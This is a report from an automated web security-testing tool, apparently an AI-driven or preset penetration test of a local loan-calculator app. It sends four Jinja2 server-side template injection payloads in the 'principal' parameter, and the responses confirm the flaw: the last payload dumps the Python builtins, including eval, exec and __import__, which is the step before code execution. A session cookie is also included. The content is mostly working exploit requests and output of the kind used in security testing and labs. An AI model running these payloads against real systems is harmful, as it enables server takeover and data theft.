# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_engine_fingerprint_probe
- **Call ID**: 3KvYW7e2uvYASOrfMQoq1HAnDV9

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32890
concurrent: 4
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.atZ0Ow.5F6h7p9N-FTxPFTJH-hjqoggkBo'
https: auto
max-body-size: 4096
method: GET
paths: |-
    /total_loan_payments?principal=%7B%25raw%25%7D%7B%7B7%2A7%7D%7D%7B%25endraw%25%7D&payment=100&term=60
    /total_loan_payments?principal=%7B%25%20if%201%3D%3D1%20%25%7Da%7B%25%20endif%20%25%7D&payment=100&term=60
    /total_loan_payments?principal=%7B%7B%20%27%27.__class__%20%7D%7D&payment=100&term=60
    /total_loan_payments?principal=%7B%7B%20lipsum.__globals__%5B%27__builtins__%27%5D%20%7D%7D&payment=100&term=60
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/4] /total_loan_payments?principal=%7B%25%20if%201%3D%3D1%20%25%7Da%7B%25%20endif%20%25%7D&payment=100&term=60 -> Status: 200, Size: 130 bytes
[info] [3/4] /total_loan_payments?principal=%7B%7B%20%27%27.__class__%20%7D%7D&payment=100&term=60 -> Status: 200, Size: 156 bytes
[info] [1/4] /total_loan_payments?principal=%7B%25raw%25%7D%7B%7B7%2A7%7D%7D%7B%25endraw%25%7D&payment=100&term=60 -> Status: 200, Size: 136 bytes
[info] [4/4] /total_loan_payments?principal=%7B%7B%20lipsum.__globals__%5B%27__builtins__%27%5D%20%7D%7D&payment=100&term=60 -> Status: 200, Size: 9377 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-220349455.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /total_loan_payments?principal=%7B%25%20if%201%3D%3D1%20%25%7Da%7B%25%20endif%20%25%7D&payment=100&term=60
Status: 200
Size: 130 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:52:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "a" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #3 ---
Path: /total_loan_payments?principal=%7B%7B%20%27%27.__class__%20%7D%7D&payment=100&term=60
Status: 200
Size: 156 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:52:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 156


        { "loan_principal": "&lt;class &#39;str&#39;&gt;" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #1 ---
Path: /total_loan_payments?principal=%7B%25raw%25%7D%7B%7B7%2A7%7D%7D%7B%25endraw%25%7D&payment=100&term=60
Status: 200
Size: 136 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:52:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 136


        { "loan_principal": "{{7*7}}" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #4 ---
Path: /total_loan_payments?principal=%7B%7B%20lipsum.__globals__%5B%27__builtins__%27%5D%20%7D%7D&payment=100&term=60
Status: 200
Size: 9377 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:52:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 9377


        { "loan_principal": "{&#39;__name__&#39;: &#39;builtins&#39;, &#39;__doc__&#39;: &#34;Built-in functions, exceptions, and other objects.\n\nNoteworthy: None is the `nil&#39; object; Ellipsis represents `...&#39; in slices.&#34;, &#39;__package__&#39;: &#39;&#39;, &#39;__loader__&#39;: &lt;class &#39;_frozen_importlib.BuiltinImporter&#39;&gt;, &#39;__spec__&#39;: ModuleSpec(name=&#39;builtins&#39;, loader=&lt;class &#39;_frozen_importlib.BuiltinImporter&#39;&gt;, origin=&#39;built-in&#39;), &#39;__build_class__&#39;: &lt;built-in function __build_class__&gt;, &#39;__import__&#39;: &lt;built-in function __import__&gt;, &#39;abs&#39;: &lt;built-in function abs&gt;, &#39;all&#39;: &lt;built-in function all&gt;, &#39;any&#39;: &lt;built-in function any&gt;, &#39;ascii&#39;: &lt;built-in function ascii&gt;, &#39;bin&#39;: &lt;built-in function bin&gt;, &#39;breakpoint&#39;: &lt;built-in function breakpoint&gt;, &#39;callable&#39;: &lt;built-in function callable&gt;, &#39;chr&#39;: &lt;built-in function chr&gt;, &#39;compile&#39;: &lt;built-in function compile&gt;, &#39;delattr&#39;: &lt;built-in function delattr&gt;, &#39;dir&#39;: &lt;built-in function dir&gt;, &#39;divmod&#39;: &lt;built-in function divmod&gt;, &#39;eval&#39;: &lt;built-in function eval&gt;, &#39;exec&#39;: &lt;built-in function exec&gt;, &#39;format&#39;: &lt;built-in function format&gt;, &#39;getattr&#39;: &lt;built-in function getattr&gt;, &#39;globals&#39;: &lt;built-in function globals&gt;, &#39;hasattr&#39;: &lt;built-in function hasattr&gt;, &#39;hash&#39;: &lt;built-in function hash&gt;, &#39;hex&#39;: &lt;built-in function hex&gt;, &#39;id&#39;: &lt;built-in function id&gt;, &#39;input&#39;: &lt;built-in function input&gt;, &#39;isinstance&#39;: &lt;built-in function isinstance&gt;, &#39;issubclass&#39;: &lt;built-in function issubclass&gt;, &#39;iter&#39;: &lt;built-in function iter&gt;, &#39;len&#39;: &lt;built-in function len&gt;, &#39;locals&#39;: &lt;built-in function locals&gt;, &#39;max&#39;: &lt;built-in function max&gt;, &#39;min&#39;: &lt;built-in function min&gt;, &#39;next&#39;: &lt;built-in function next&gt;, &#39;oct&#39;: &lt;built-in function oct&gt;, &#39;ord&#39;: &lt;built-in function ord&gt;, &#39;pow&#39;: &lt;built-in function pow&gt;, &#39;print&#39;: &lt;built-in function print&gt;, &#39;repr&#39;: &lt;built-in function repr&gt;, &#39;round&#39;: &lt;built-in function round&gt;, &#39;setattr&#39;: &lt;built-in function setattr&gt;, &#39;sorted&#39;: &lt;built-in function sorted&gt;, &#39;sum&#39;: &lt;built-in function sum&gt;, &#39;vars&#39;: &lt;built-in function vars&gt;, &#39;None&#39;: None, &#39;Ellipsis&#39;: Ellipsis, &#39;NotImplemented&#39;: NotImplemented, &#39;False&#39;: False, &#39;True&#39;: True, &#39;bool&#39;: &lt;class &#39;bool&#39;&gt;, &#39;memoryview&#39;: &lt;class &#39;memoryview&#39;&gt;, &#39;bytearray&#39;: &lt;class &#39;bytearray&#39;&gt;, &#39;bytes&#39;: &lt;class &#39;bytes&#39;&gt;, &#39;classmethod&#39;: &lt;class &#39;classmethod&#39;&gt;, &#39;complex&#39;: &lt;class &#39;complex&#39;&gt;, &#39;dict&#39;: &lt;class &#39;dict&#39;&gt;, &#39;enumerate&#39;: &lt;class &#39;enumerate&#39;&gt;, &#39;filter&#39;: &lt;class &#39;filter&#39;&gt;, &#39;float&#39;: &lt;class &#39;float&#39;&gt;, &#39;frozenset&#39;: &lt;class &#39;frozenset&#39;&gt;, &#39;property&#39;: &lt;class &#39;property&#39;&gt;, &#39;int&#39;: &lt;class &#39;int&#39;&gt;, &#39;list&#39;: &lt;class &#39;list&#39;&gt;, &#39;map&#39;: &lt;class &#39;map&#39;&gt;, &#39;object&#39;: &lt;class &#39;object&#39;&gt;, &#39;range&#39;: &lt;class &#39;range&#39;&gt;, &#39;reversed&#39;: &lt;class &#39;reversed&#39;&gt;, &#39;set&#39;: &lt;class &#39;set&#39;&gt;, &#39;slice&#39;: &lt;class &#39;slice&#39;&gt;, &#39;staticmethod&#39;: &lt;class &#39;staticmethod&#39;&gt;, &#39;str&#39;: &
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /total_loan_payments?principal=%7B%25%20if%20...   200      130       
[info] 3      /total_loan_payments?principal=%7B%7B%20%27%2...   200      156       
[info] 1      /total_loan_payments?principal=%7B%25raw%25%7...   200      136       
[info] 4      /total_loan_payments?principal=%7B%7B%20lipsu...   200      9377      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
